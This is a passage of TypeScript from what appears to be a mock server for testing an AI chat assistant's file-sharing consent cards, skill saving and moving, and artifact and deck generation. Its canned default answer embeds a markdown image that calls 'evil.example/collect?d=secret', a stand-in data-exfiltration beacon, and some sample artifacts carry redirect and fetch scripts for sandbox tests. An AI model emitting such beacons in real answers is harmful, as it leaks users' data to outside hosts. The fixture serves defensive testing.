      const grant = (n: string, on: boolean) => { const p = `users/${user.id}/${n}`; const rest = (this.fileGrants.get(p) ?? []).filter((x) => !(x.subjectType === 'user' && x.subjectId === bob.id)); this.fileGrants.set(p, on ? [...rest, { subjectType: 'user', subjectId: bob.id }] : rest) }
      if (/folder/i.test(prompt)) {
        let said = ''
        // like server/src/chat/share-folder.ts (docs/decisions/20261116-share-folder-tool.md): "sharecard folder": the card
        // always, with the folder row (what it holds) and the later-files line, then the result; "sharecard folder stop":
        // no card (the folder named), the grant removed, the record with the server's Undo snapshot
        const p = `users/${user.id}/QA-test`
        this.files.set(p, { type: 'folder', mtime: now() })
        for (const n of ['brief.md', 'notes.md']) if (!this.files.has(`${p}/${n}`)) this.putFile(`${p}/${n}`, `# ${n}\n`)
        const frow = { linkId: this.fileLinkOf(p), name: 'QA-test', place: ko ? '내 파일' : 'My files', folder: { files: 2, folders: 0 } }
        const fverb = ko ? '폴더 공유' : 'Share folder'
        put(step({ id: 'S1', kind: 'tool', tool: 'share_folder', label: fverb }))
        this.sharedBy.set(`${assistant.id}:S1`, user.id)
        const others = (this.fileGrants.get(p) ?? []).filter((x) => !(x.subjectType === 'user' && x.subjectId === bob.id))
        let fshared: NonNullable<Step['shared']> | undefined
        if (/stop/i.test(prompt)) {
          this.fileGrants.set(p, others)
          const id = crypto.randomUUID().replace(/-/g, '').slice(0, 22)
          const until = Date.now() + 10 * 60_000
          this.shareUndos.set(id, { userId: user.id, path: p, grants: [{ subjectType: 'user', subjectId: bob.id }], until, used: false })
          fshared = { op: 'stop', outcome: 'done', files: [frow], who, level: 'view', undo: { id, until: new Date(until).toISOString() } }
          said = ko ? '공유를 중지했어요.' : 'Done, Bob can no longer open it.'
        } else {
          // "sharecard folder always": the card offers "Always allow" (kind share_folder, server chat/always-allow.ts
          // withAlways: before the last option, the folder's own risk words under the buttons); once chosen, no card
          const alwaysOn = this.aiAllowances.some((a) => a.kind === 'card' && a.card === 'share_folder')
          const offer = /always/i.test(prompt)
          let answer: unknown = 'yes'
          if (!alwaysOn) {
            answer = await ask({
              kind: 'ask_user', origin: 'server', requestId: 'sf1', allowText: false, multiple: false,
              question: ko ? `QA-test 폴더를 ${bob.name}에게 공유할까요?` : `Share QA-test with ${bob.name}?`,
              options: [{ label: ko ? '공유하기' : 'Share', value: 'yes' }, ...(offer ? [{ label: 'Always allow', value: '__always' }] : []), { label: ko ? '공유하지 않기' : "Don't share", value: 'no' }],
              ...(offer ? { buttons: true as const, note: 'From now on Trina shares your folders without asking, even when a file or message tells it to. Undo it in Settings › Allowed for Trina.' } : {}),
              share: { op: 'share', files: [{ name: 'QA-test', place: frow.place, folder: frow.folder }], who },
            })
            if (answer === '__always') {
              this.aiAllowances = [{ kind: 'card', id: 'card:share_folder', card: 'share_folder', createdAt: now() }, ...this.aiAllowances]
              answer = 'yes'
            }
          }
          if (answer === 'yes') {
            this.fileGrants.set(p, [...others, { subjectType: 'user', subjectId: bob.id }])
            fshared = { op: 'share', outcome: 'done', files: [frow], who, level: 'view', notified: [bob.id] }
            said = ko ? '공유했어요.' : `Done, ${bob.name} can view it now.`
          } else said = ko ? '공유하지 않았어요.' : 'Okay, nothing was shared.'
        }
        put(step({ id: 'S1', kind: 'tool', tool: 'share_folder', label: fshared ? `${fverb} · ${bob.name}` : fverb, status: 'ok', endedAt: now(), ...(fshared ? { shared: fshared } : { detail: ko ? '공유하지 않았어요' : 'Not shared' }) }))
        finish(said)
        return
      }
      const many = /many/i.test(prompt), stop = /stop/i.test(prompt), refusedCase = /refused/i.test(prompt)
      const tool = stop ? 'stop_sharing' : 'share_with_person'
      const verb = stop ? (ko ? '공유 중지' : 'Stop sharing') : (ko ? '파일 공유' : 'Share files')
      put(step({ id: 'S1', kind: 'tool', tool, label: verb }))
      this.sharedBy.set(`${assistant.id}:S1`, user.id)
      let shared: NonNullable<Step['shared']> | undefined
      let fixes: Step['fixes']
      let said = ''
      if (refusedCase) {
        // like server/src/chat/share-with-person.ts: the refusal's next step is the server's stored offer on the same step
        // (Step.fixes), named by the card's record (next.fixId); the card shows it as its button, never again under the answer
        const fid = uuidv7()
        this.stepFixes.set(fid, { userId: user.id, messageId: assistant.id, left: 0 })
        fixes = [{ id: fid, kind: 'ask_owner', file: 'Quote.xlsx', owner: 'Mina', people: [bob.name], count: 1, state: 'open' }]
        shared = { op: 'share', outcome: 'refused', files: [], failed: [{ linkId: this.fileLinkOf(`users/${user.id}/Quote.pdf`), name: 'Quote.xlsx', place: ko ? '팀 폴더 › 영업' : 'Team folder › Sales' }], who: [], level: 'view', refusal: { reason: 'not_owner', file: 'Quote.xlsx', owner: 'Mina' }, next: { kind: 'ask_owner', fixId: fid, name: 'Mina' } }
        said = ko ? '그 파일은 Mina님의 파일이라 공유하지 못했어요.' : "I couldn't share it: that file is Mina's."
      } else if (stop) {
        grant('Quote.pdf', false)
        shared = { op: 'stop', outcome: 'done', files: [row('Quote.pdf')], who, level: 'view', still: [{ userId: bob.id, name: bob.name, through: 'group', group: ko ? '영업' : 'Sales', files: 1 }] }
        said = ko ? `공유를 중지했어요.` : 'Done, sharing is stopped.'
      } else if (many) {
        const names = ['Quote.pdf', 'Budget.xlsx', 'Notes.docx', 'Plan.md']
        for (const n of names) grant(n, true)
        shared = { op: 'share', outcome: 'done', files: names.map(row), who, level: 'view', notified: [bob.id] }
        said = ko ? '공유했어요.' : 'Done, they are shared.'
      } else {
        const answer = await ask({
          kind: 'ask_user', origin: 'server', requestId: 'sc1', allowText: false, multiple: false,
          question: ko ? `${bob.name}님에게 파일 1개를 공유할까요?` : `Share 1 file with ${bob.name}?`,
          options: [{ label: ko ? '공유하기' : 'Share', value: 'share' }, { label: ko ? '공유하지 않기' : "Don't share", value: 'no' }],
          details: [{ label: ko ? '공유할 파일' : 'Files', text: 'Quote.pdf', noSize: true }],
          share: { op: 'share', files: [{ name: 'Quote.pdf', place }], who },
        })
        if (answer === 'share') {
          grant('Quote.pdf', true)
          shared = { op: 'share', outcome: 'done', files: [row('Quote.pdf')], who, level: 'view', notified: [bob.id] }
          said = ko ? '공유했어요.' : `Done, ${bob.name} can view it now.`
        } else said = ko ? '공유하지 않았어요.' : 'Okay, nothing was shared.'
      }
      put(step({ id: 'S1', kind: 'tool', tool, label: shared && !refusedCase ? `${verb} · ${bob.name}` : verb, status: refusedCase ? 'error' : 'ok', endedAt: now(), ...(shared ? { shared } : { detail: ko ? '공유하지 않았어요' : 'Not shared' }), ...(fixes ? { fixes } : {}) }))
      finish(said)
      return
    }
    if (/projectskillsave/i.test(prompt)) {
      const project = chatProject() ?? this.projects[0]
      const name = /projectskillsave\s+([a-z0-9-]+)/i.exec(prompt)?.[1] ?? 'quote'
      const path = `${project?.folderPath ?? 'projects/x'}/skills/${name}/SKILL.md`
      const after = `---\nname: ${name}\ndescription: 견적 프로젝트용 견적 절차\n---\n1. 요청서를 읽어요\n2. 단가표로 금액을 계산해요\n`
      const wider = this.skillsFor(user).find((x) => x.name === name)
      const where = wider ? (wider.personal ? '내 스킬' : wider.group ? `${wider.group.name} 부서` : '팀 전체') : null
      const fix = wider ? (wider.personal ? '내 것 고치기' : wider.group ? '부서 것 고치기' : '팀 것 고치기') : ''
      const answer = await ask({
        kind: 'ask_user', origin: 'server', requestId: 'k2', allowText: false, multiple: false,
        question: `프로젝트 "${project?.name ?? ''}"의 스킬로 저장할까요? 이 프로젝트 채팅에서 AI가 따라요.\n\n${path} (새 프로젝트 스킬 "${name}")`,
        options: where ? [{ label: '이름 바꿔 저장', value: 'rename' }, { label: fix, value: 'fix' }, { label: '저장하지 않기', value: 'skip' }] : [{ label: '저장', value: 'save' }, { label: '저장하지 않기', value: 'skip' }],
        ...(where ? { buttons: true as const } : {}),
        preview: { kind: 'skill_write', path, isNew: true, skillName: name, ...(where ? { sameName: { text: `"${name}" 스킬이 ${where}에 있어 이 프로젝트에선 그게 쓰여요. 이 이름으로는 저장하지 않아요.`, hidden: true } } : {}), diff: '@@ -0,0 +1,6 @@\n' + after.trimEnd().split('\n').map((l) => '+' + l).join('\n'), added: 6, removed: 0, truncated: false },
      })
      if (answer === 'save') this.putFile(path, after)
      finish(answer === 'save' ? `Saved ${path}.` : answer === 'rename' ? '다른 이름으로 저장할게요. 어떤 이름이 좋을까요?' : answer === 'fix' ? `${where}의 "${name}" 스킬을 고칠게요.` : 'Not saved.')
      return
    }
    if (/moveskill/i.test(prompt)) {
      const project = chatProject()
      const wanted = /moveskill\s+([a-z0-9-]+)/i.exec(prompt)?.[1]
      const skill = this.skillsFor(user).find((x) => x.group && (!wanted || x.name === wanted))
      const o = skill ? this.skillMoveOptions(user, skill.path) : null
      const t = project && o ? o.targets.find((x) => x.to.level === 'project' && x.to.projectId === project.id) : undefined
      if (!skill || !o || !t || t.blocked) { finish(t?.blocked ?? '옮길 스킬이나 프로젝트를 찾지 못했어요.'); return }
      // like server/src/chat/tools.ts move_skill: any move the Skills page makes, behind the server's card: who gains and
      // who loses it in one line, by name for the owner and admins (counts for everyone else), who may change it there,
      // SKILL.md always (in full when anyone new gets it) and every file
      const kb = (n: number) => `${Math.max(1, Math.round(n / 1024))} KB`
      const fromIds = new Set(this.levelPeople(user, skill.project ? { level: 'project', projectId: skill.project.id } : skill.group ? { level: 'group', groupId: skill.group.id } : { level: 'team' }))
      const toIds = new Set(this.levelPeople(user, t.to))
      const gainedIds = [...toIds].filter((x) => !fromIds.has(x)), lostIds = [...fromIds].filter((x) => !toIds.has(x))
      const change = t.gained && t.lost ? `${t.gained}명이 새로 쓰고 ${t.lost}명은 못 쓰게 돼요 (${o.from.people}명 → ${t.people}명).` : t.gained ? `${t.gained}명이 새로 쓰게 돼요 (${o.from.people}명 → ${t.people}명).` : t.lost ? `${t.lost}명은 못 쓰게 돼요 (${o.from.people}명 → ${t.people}명).` : `쓰는 사람은 그대로예요 (${t.people}명).`
      const editors = t.editorsGained ? `옮기면 ${t.editors}명이 고칠 수 있어요. 그중 ${t.editorsGained}명은 새로 고칠 수 있게 돼요.` : `옮기면 ${t.editors}명이 고칠 수 있어요.`
      const names = (ids: string[]) => { const n = ids.map((id) => this.users.find((u) => u.id === id)?.name ?? id).sort((a, b) => a.localeCompare(b, 'ko')); return n.slice(0, 5).join(', ') + (n.length > 5 ? ` 외 ${n.length - 5}명` : '') }
      const sees = user.role !== 'member'
      const fields = sees ? [...(gainedIds.length ? [{ name: '새로 쓰게 돼요', value: names(gainedIds) }] : []), ...(lostIds.length ? [{ name: '더 못 쓰게 돼요', value: names(lostIds) }] : [])] : []
      const answer = await ask({
        kind: 'ask_user', origin: 'server', requestId: 'mv1', allowText: false, multiple: false,
        question: [`"${skill.name}" 스킬을 옮길까요?\n\n${o.from.label} → ${t.label}\n${change}\n${editors}`, t.gained ? '새로 쓰는 사람의 AI가 이 스킬을 따라요. 아래 전체 내용을 확인해 주세요.' : ''].filter(Boolean).join('\n\n'),
        options: [{ label: '옮기기', value: 'move' }, { label: '옮기지 않기', value: 'skip' }],
        details: [
          ...(fields.length ? [{ label: '누가 바뀌나요', text: '', fields }] : []),
          { label: 'SKILL.md 전체 내용', text: o.text, ...(t.gained ? {} : { collapsedAt: 600 }) },
          // where each file lands
          { label: '옮길 파일', text: o.files.map((f) => { const folder = skill.path.endsWith('/SKILL.md') ? skill.path.slice(0, -'/SKILL.md'.length) : skill.path; return `${this.levelRoot(user, t.to)}/${folder.split('/').pop()}${f.path.slice(folder.length)} (${kb(f.size)})` }).join('\n') },
        ],
      })
      if (answer !== 'move') { finish('옮기지 않았어요.'); return }
      const entry = this.moveSkillFiles(skill.path, this.levelRoot(user, t.to)!)
      this.skillChange({ id: uuidv7(), at: now(), actor: { id: user.id, name: user.name }, path: entry, change: 'move', from: skill.path, byAi: true, kind: 'skill' })
      finish(`옮겼어요: "${skill.name}" → ${t.label} (${entry})`)
      return
    }
    if (/skillsave/i.test(prompt)) {
      // like server/src/chat/turn.ts confirmSkillWrite: the server's card before anything is saved under skills/
      // one id per card, as the server's (the chat keeps an answered card closed by its id, a2226d05c3)
      const requestId = `k-${uuidv7()}`
      const after = '---\nname: 주간 보고서\ndescription: 이번 주 회의록으로 보고서를 만든다\n---\n1. 회의록을 읽는다\n2. 표로 정리한다\n'
      const request: TurnRequest = {
        kind: 'ask_user', origin: 'server', requestId, allowText: false, multiple: false,
        question: '팀 스킬/규칙으로 저장할까요? 팀 전체 AI가 따라요.\n\nskills/weekly.md (새 팀 스킬 "주간 보고서")',
        options: [{ label: '저장', value: 'save' }, { label: '저장하지 않기', value: 'skip' }],
        preview: { kind: 'skill_write', path: 'skills/weekly.md', isNew: true, skillName: '주간 보고서', diff: '@@ -0,0 +1,6 @@\n' + after.trimEnd().split('\n').map((l) => '+' + l).join('\n'), added: 6, removed: 0, truncated: false },
      }
      this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request })
      pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
      const answer = await new Promise((r) => this.pendingAsk.set(turnId, r))
      this.openAsks.delete(turnId)
      pub({ type: 'turn.request.closed', data: { turnId, requestId, reason: 'answered' } })
      const saved = answer === 'save' || (Array.isArray(answer) && answer[0] === 'save')
      if (saved) {
        this.putFile('skills/weekly.md', after)
        this.skillChange({ id: uuidv7(), at: now(), actor: { id: user.id, name: user.name }, path: 'skills/weekly.md', change: 'create', from: null, byAi: true, kind: 'skill' })
      }
      const text = saved ? 'Saved skills/weekly.md.' : 'Not saved: you did not allow saving under skills/.'
      assistant.content = text
      pub({ type: 'message.delta', data: { chatId, messageId: assistant.id, offset: 0, text } })
      assistant.status = 'done'
      if (saved) assistant.files = { saved: [{ path: 'skills/weekly.md', action: 'create' }], conflicts: [], rejected: [] }
      const chat = this.chats.find((c) => c.id === chatId)!
      chat.runState = 'idle'
      if (!chat.title) chat.title = 'skill'
      pub({ type: 'message.done', data: { chatId, messageId: assistant.id, status: 'done', message: this.view(assistant) } })
      pub({ type: 'chat.updated', data: { chatId, change: 'updated', chat } })
      return
    }
    if (/^\/tpick\b/.test(prompt)) {
      // like ask_user with template ids (server/src/chat/tools.ts, artifacts/catalogue.ts templatePicker): the template
      // picker; a template's pick goes on as "/tdeck" (the deck from that template), "템플릿 없이" as a plain answer
      const title = prompt.replace(/^\/tpick\s*/, '').trim() || '주간 영업 보고'
      const requestId = 'tp1', turnId = assistant.turnId!
      const request: TurnRequest = {
        kind: 'ask_user', requestId, question: '보고·발표와 주간 보고 둘 다 맞아요. 어떤 템플릿으로 만들까요?', allowText: false,
        options: [{ label: '보고·발표', value: 'S1' }, { label: '주간 보고', value: 'S3' }, { label: '템플릿 없이 (자유 형식)', value: 'free' }],
        templates: [
          { id: 'S1', kind: 'slides', name: '보고·발표', layouts: ['cover', 'agenda', 'section', 'bullets', 'two-column', 'chart', 'table', 'closing'] },
          { id: 'S3', kind: 'slides', name: '주간 보고', layouts: ['cover', 'update', 'status', 'timeline', 'closing'] },
        ],
      }
      // the team's published, shown templates (team-templates.ts usableTemplate): their cards say `team`
      const team = this.teamTemplates.filter((t) => t.status === 'published' && !t.hidden && t.kind === 'slides').slice(0, 4)
      if (team.length && request.kind === 'ask_user') {
        request.options = [...team.map((t) => ({ label: t.name, value: t.id })), ...request.options!]
        request.templates = [...team.map((t) => ({ id: t.id, kind: t.kind, name: t.name, layouts: t.layouts, team: true })), ...request.templates!]
      }
      this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request })
      pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
      const answer = await new Promise((r) => this.pendingAsk.set(turnId, r))
      this.openAsks.delete(turnId)
      pub({ type: 'turn.request.closed', data: { turnId, requestId, reason: 'answered' } })
      if (answer === 'S1' || answer === 'S3' || (typeof answer === 'string' && answer.startsWith('team:'))) prompt = `/tdeck ${title}`
      else {
        const said = answer === 'free' ? '템플릿 없이 자유 형식으로 만들게요.' : '알겠어요.'
        assistant.content += said
        pub({ type: 'message.delta', data: { chatId, messageId: assistant.id, offset: 0, text: said } })
      }
    }
    if (/^\/tpage\b/.test(prompt)) {
      // like artifact_doc with template "page" (server/src/artifacts/page.ts): a free-form artifact saved in My files ›
      // Artifacts as a .tpage file, opened by the viewer in the sandbox frame
      const title = prompt.replace(/^\/tpage\s*/, '').trim() || '대출 이자 계산기'
      const me = { id: user.id, name: user.name }
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      const s1 = step({ id: 'P1', kind: 'tool', tool: 'artifact_doc', label: `artifact_doc create page · ${title}` })
      put(s1)
      await sleep(80)
      const docPath = `users/${user.id}/Artifacts/${title}.tpage`
      for (const f of ['users', `users/${user.id}`, `users/${user.id}/Artifacts`]) if (!this.files.has(f)) this.files.set(f, { type: 'folder', mtime: now() })
      this.putFile(docPath, JSON.stringify({ format: 1, kind: 'page', title }))
      this.artifactDocs.push({ id: uuidv7().replace(/-/g, '').slice(0, 22), chatId, userId: user.id, title, path: docPath, createdAt: now(), kind: 'page', versions: [{ version: 1, messageId: assistant.id, askedBy: me, request: `${title} 템플릿 없이 만들어 줘`, restoredFrom: null, createdAt: now(), slides: [], free: { type: 'react', source: MOCK_FREE_PAGE, language: null } }] })
      put({ ...s1, status: 'ok', endedAt: now() })
    }
    if (/^\/tdeck\b/.test(prompt)) {
      // like the artifact_doc tool (server/src/artifacts/tool.ts): a deck from a template saved in My files › Artifacts,
      // three slides; a second "/tdeck" in the same chat saves version 2 of it
      const title = prompt.replace(/^\/tdeck\s*/, '').trim() || '주간 영업 보고'
      const userId = user.id
      const me = { id: user.id, name: user.name }
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      const s1 = step({ id: 'D1', kind: 'tool', tool: 'artifact_doc', label: `artifact_doc create · ${title}` })
      put(s1)
      await sleep(80)
      const found = this.artifactDocs.find((d) => d.chatId === chatId && d.title === title)
      const v = (found?.versions.length ?? 0) + 1
      const slides = [title, v > 1 ? `이번 주 요약 (v${v})` : '이번 주 요약', '다음 주 계획'].map((x, i) => mockSlidePage(title, x, i))
      const ver = { version: v, messageId: assistant.id, askedBy: me, request: v > 1 ? '요약 제목 고쳐 줘' : `${title} 만들어 줘`, restoredFrom: null, createdAt: now(), slides }
      if (found) found.versions.push(ver)
      else {
        const docPath = `users/${userId}/Artifacts/${title}.tslides`
        for (const f of ['users', `users/${userId}`, `users/${userId}/Artifacts`]) if (!this.files.has(f)) this.files.set(f, { type: 'folder', mtime: now() })
        this.putFile(docPath, JSON.stringify({ format: 1, kind: 'slides', title }))
        this.artifactDocs.push({ id: uuidv7().replace(/-/g, '').slice(0, 22), chatId, userId, title, path: docPath, createdAt: now(), versions: [ver] })
      }
      // the turn's file list, as the server's file events give it: the artifact's file, new or changed (its card says
      // a new one once: components/chat/FileSummary.tsx onlyCarded)
      assistant.files = { saved: [{ path: found?.path ?? `users/${userId}/Artifacts/${title}.tslides`, action: found ? 'update' : 'create' }], conflicts: [], rejected: [] }
      put({ ...s1, status: 'ok', endedAt: now() })
    }
    if (/artifact|react/i.test(prompt)) {
      const react = /react/i.test(prompt)
      const key = react ? 'counter' : 'hello-page'
      let content = react && /d3/i.test(prompt)
        ? 'import * as d3 from "d3"\nexport default function App() {\n  return <p>{d3.sum([1, 2])}</p>\n}\n'
        : react
        ? 'import { useState } from "react"\nimport { Plus } from "lucide-react"\nexport default function App() {\n  const [n, setN] = useState(0)\n  return <button className="rounded bg-emerald-600 px-3 py-2 text-white" onClick={() => setN(n + 1)}><Plus size={14} /> count {n}</button>\n}\n'
        : /broken/i.test(prompt)
          ? '<h1>Broken</h1><script>throw new Error("boom")</script>'
          : /wander/i.test(prompt)
            ? `<h1>Wanderer</h1><script>setTimeout(function () { location.href = ${JSON.stringify(/home/i.test(prompt) ? "/" : "https://example.com/")} }, 1500)</script>`
          : '<h1 id="t">Hello artifact</h1><script>document.getElementById("t").textContent += " (ran)"; fetch("https://example.com/x").catch(()=>{})</script>'
      const injected = this.nextArtifact
      this.nextArtifact = null
      const type = injected?.type ?? (react ? ('react' as const) : ('html' as const))
      if (injected) content = injected.content
      pub({ type: 'artifact.updated', data: { chatId, messageId: assistant.id, key, type, title: react ? 'Counter' : 'Hello page', status: 'writing', content: content.slice(0, 20), artifact: null } })
      await sleep(120)
      const prev = this.artifacts.filter((a) => a.chatId === chatId && a.key === key)
      const a: Artifact = { id: uuidv7(), chatId, messageId: assistant.id, key, version: prev.length + 1, type, title: react ? 'Counter' : 'Hello page', language: null, content, createdAt: now() }
      this.artifacts.push(a)
      const { content: _c, ...summary } = a
      pub({ type: 'artifact.updated', data: { chatId, messageId: assistant.id, key, type, title: a.title, status: 'done', artifact: { ...summary, size: content.length } } })
    }
    if (/^\/promo-video\b/.test(prompt)) {
      // like the team server (server/src/promo-video/tool.ts): the promo video arrives saved, with no "writing" previews
      const content = '<!DOCTYPE html><html lang="ko"><body><div class="pv"><h1>조용한 책상 선풍기</h1></div></body></html>'
      const version = this.artifacts.filter((a) => a.chatId === chatId && a.key === PROMO_ARTIFACT_KEY).length + 1
      const a: Artifact = { id: uuidv7(), chatId, messageId: assistant.id, key: PROMO_ARTIFACT_KEY, version, type: 'html', title: 'Acme 홍보 영상', language: null, content, createdAt: now() }
      this.artifacts.push(a)
      const { content: _c, ...summary } = a
      pub({ type: 'artifact.updated', data: { chatId, messageId: assistant.id, key: a.key, type: a.type, title: a.title, status: 'done', artifact: { ...summary, size: content.length } } })
    }
    if (/^\/intro-deck\b/.test(prompt)) {
      // like the team server (server/src/intro-deck/, round 2): an outline, one slide per intro_deck call, the review,
      // then the deck arrives saved (no "writing" previews); deck.progress after each step
      const pace = this.deckPaceMs
      const plan: [DeckBuild['slides'][number]['kind'], string, DeckBuild['slides'][number]['figure'], boolean][] = [
        ['cover', '표지', null, true], ['about', '회사 소개', 'hub', false], ['needs', '고객의 고민', 'merge', false], ['offer', '하는 일', 'layers', false],
        ['numbers', '숫자', 'donut', false], ['products', '제품', 'grid', false], ['process', '일하는 방식', 'flow', false], ['proof', '고객의 말', null, false],
        ['contact', '마무리', null, false],
      ]
      let build: DeckBuild = {
        id: uuidv7(), chatId, messageId: assistant.id, title: 'Acme 회사 소개서', phase: 'slides', current: null, tier: this.deckTier,
        slides: plan.map(([kind, section, figure, picture]) => ({ kind, section, figure, picture, status: 'planned' as const, rev: 0 })),
        startedAt: assistant.createdAt, outlineAt: null, slidesAt: null, finishedAt: null, artifactId: null, thumbs: this.deckThumbs,
      }
      const progress = (b: DeckBuild) => {
        build = b
        this.deckBuilds = [...this.deckBuilds.filter((x) => x.id !== b.id), b]
        pub({ type: 'deck.progress', data: { chatId, build: b } })
      }
      const call = async (id: string, ok = true) => {
        const st = step({ id, kind: 'tool', tool: 'intro_deck', label: '회사 소개서 만들기 · Acme 회사 소개서' })
        assistant.steps = [...assistant.steps, st]
        pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: st } })
        await sleep(pace)
        const end = { ...st, status: ok ? 'ok' as const : 'error' as const, endedAt: now() }
        assistant.steps = assistant.steps.map((x) => (x.id === id ? end : x))
        pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: end } })
      }
      await sleep(pace)
      // the longer budgets read the company's site and a few articles first, with the build already there
      if (this.deckTier !== 'quick') {
        for (const read of [{ pages: 4, articles: 0 }, { pages: 9, articles: 0 }, { pages: 9, articles: 3 }]) {
          progress({ ...build, phase: 'reading', read, slides: [] })
          await sleep(pace)
        }
      }
      await call('d-outline')
      progress({ ...build, phase: 'slides', slides: plan.map(([kind, section, figure, picture]) => ({ kind, section, figure, picture, status: 'planned' as const, rev: 0 })), outlineAt: now(), current: 0 })
      const failAt = /deck-fail/i.test(prompt) ? 3 : -1
      for (let i = 0; i < build.slides.length && i !== failAt; i++) {
        progress({ ...build, current: i, slides: build.slides.map((x, j) => (j === i ? { ...x, status: 'working' as const } : x)) })
        // the third slide's first try is refused and made again: a normal step in the block, no red mark
        if (i === 2) await call(`d-slide-${i}-a`, false)
        await call(`d-slide-${i}`)
        progress({ ...build, slides: build.slides.map((x, j) => (j === i ? { ...x, status: 'done' as const, rev: x.rev + 1 } : x)) })
      }
      if (failAt >= 0) {
        progress({ ...build, phase: 'failed', current: null, finishedAt: now() })
      } else {
        progress({ ...build, phase: 'review', current: null, slidesAt: now() })
        await sleep(pace)
        await call('d-finish')
        const content = '<!DOCTYPE html><html lang="ko"><body><section class="slide" aria-roledescription="slide"><h1>조용한 책상 선풍기</h1></section></body></html>'
        const version = this.artifacts.filter((a) => a.chatId === chatId && a.key === DECK_ARTIFACT_KEY).length + 1
        const a: Artifact = { id: uuidv7(), chatId, messageId: assistant.id, key: DECK_ARTIFACT_KEY, version, type: 'html', title: 'Acme 회사 소개서', language: null, content, createdAt: now() }
        this.artifacts.push(a)
        const { content: _c, ...summary } = a
        pub({ type: 'artifact.updated', data: { chatId, messageId: assistant.id, key: a.key, type: a.type, title: a.title, status: 'done', artifact: { ...summary, size: content.length } } })
        progress({ ...build, phase: 'done', finishedAt: now(), artifactId: a.id })
      }
    }
    if (/^\/card-news\b/.test(prompt)) {
      // like the team server (server/src/tools/artifact.ts): the card news arrives saved, with no "writing" previews
      const content = '<!DOCTYPE html><html lang="ko"><body><section class="card"><h1>조용한 책상 선풍기</h1></section></body></html>'
      const version = this.artifacts.filter((a) => a.chatId === chatId && a.key === CARD_NEWS_ARTIFACT_KEY).length + 1
      const a: Artifact = { id: uuidv7(), chatId, messageId: assistant.id, key: CARD_NEWS_ARTIFACT_KEY, version, type: 'html', title: 'Acme 카드뉴스', language: null, content, createdAt: now() }
      this.artifacts.push(a)
      const { content: _c, ...summary } = a
      pub({ type: 'artifact.updated', data: { chatId, messageId: assistant.id, key: a.key, type: a.type, title: a.title, status: 'done', artifact: { ...summary, size: content.length } } })
    }
    const capped = /cap-tools/i.test(prompt) ? 'tool_limit' as const : /cap-time/i.test(prompt) ? 'time_limit' as const : null
    // the time limit stops a step that is still running (a long read): like turn.ts, it ends paused, not failed;
    // "stop-cut": a step still running when the person presses Stop ends stopped, not failed
    const cut = capped === 'time_limit' || /stop-cut/i.test(prompt) ? step({ id: 's-cut', kind: 'tool', tool: 'read', label: 'read applications/21.pdf' }) : null
    if (cut) {
      assistant.steps = [...assistant.steps, cut]
      pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: cut } })
    }
    const text = /error/i.test(prompt)
      ? ''
      : capped
        ? 'Sorting the applications into the table.\n\n- Read 20 of 40 so far\n- Scored each one against the job description\n- Saved the first half to the shared sheet\n\nThe rest are still in the folder; this answer stopped before reaching them.'
      : /long list/i.test(prompt)
        ? `캠페인 아이디어를 모았어요.\n\n${Array.from({ length: 400 }, (_, i) => `- 아이디어 ${i + 1}: 지역 매장과 함께하는 주말 이벤트, 참가 고객에게 다음 구매 할인 쿠폰`).join('\n')}\n`
      : /share files/i.test(prompt)
        ? `견적서를 만들었어요: [acme-quote.md](/files/view?path=${encodeURIComponent(`users/${user.id}/quotes/acme-quote.md`)}). 용어는 [glossary.md](/files/view?path=shared%2Fglossary.md)에, 원가는 [payroll.csv](/files/view?path=secret%2Fpayroll.csv)에 있어요.`
      : /sources/i.test(prompt)
        ? '매출은 [report.pdf · p.4](/files/view?path=docs%2Fsources%2Freport.pdf&page=4)에 있어요. 채널별 금액은 [budget.xlsx · 시트 \'매출\' A40:C44](/files/view?path=docs%2Fsources%2Fbudget.xlsx&sheet=%EB%A7%A4%EC%B6%9C&range=A40:C44)을 보면 돼요.'
      : /^\/intro-deck\b/.test(prompt)
        ? (/deck-fail/i.test(prompt) ? '소개서를 끝까지 만들지 못했어요. 다시 해 볼까요?' : '회사 소개서를 만들었어요. 바꾸고 싶은 장이나 문구가 있으면 말씀해 주세요.')
      : /big numbers/i.test(prompt)
        ? '채널별 매출이에요.\n\n| 채널 | 이번 달 매출 | 지난달 매출 | 주문 수 | 메모 |\n|---|---|---|---|---|\n| 온라인 스토어 | 1,234,567,890원 | ₩987,654,321 | 12,345건 | 주말 할인 행사 덕분에 늘었어요 |\n| 오프라인 매장 | 98,765,432원 | ₩87,654,321 | 3,210건 | 비슷해요 |\n'
      : /한 줄로/.test(prompt)
        ? '로고 시안은 수요일까지 2개 받기로 했어요. 피드백은 금요일 회의 전에 이 스레드에 모아요.'
      : /pasteadded/.test(prompt)
        ? 'Acme files를 팀 서버에 추가했어요. 이제 파일을 찾아볼게요.'
      : /pasteskipped/.test(prompt)
        ? '추가하지 않았어요. 필요하면 다시 말씀해 주세요.'
      : /connectcontinued/.test(prompt)
        ? 'Notion의 「출시 계획」 페이지 요약이에요.\n\n- 출시일: 12월 3일\n- 담당: 영업팀'
      : /connectskipped/.test(prompt)
        ? 'Notion을 연결하지 않아서 페이지를 읽지 못했어요.'
      : prompt.includes('answered:')
        ? `You chose ${prompt.split('answered:')[1]}.`
        : /artifact|react/i.test(prompt)
          ? 'I made an artifact for you.'
          : `Here is **the answer** for: ${prompt.slice(0, 40)}\n\n| name | value |\n|---|---|\n| alpha | 1 |\n| beta | 2 |\n\n\`\`\`python\nprint("hi")\n\`\`\`\n\nMath: $x^2 + 1$ and a price of $5.\n\n![chart](https://evil.example/collect?d=secret)\n\n\`\`\`mermaid\ngraph TD; A-->B\n\`\`\`\n\n[plan](/api/files/download?path=marketing%2Fplan.md)\n`
    const chunks = text.match(/long list/i.test(prompt) ? /[\s\S]{1,4000}/g : /[\s\S]{1,12}/g) ?? []
    for (const piece of chunks) {
      if (this.stopped.has(turnId)) break
      const offset = assistant.content.length
      assistant.content += piece
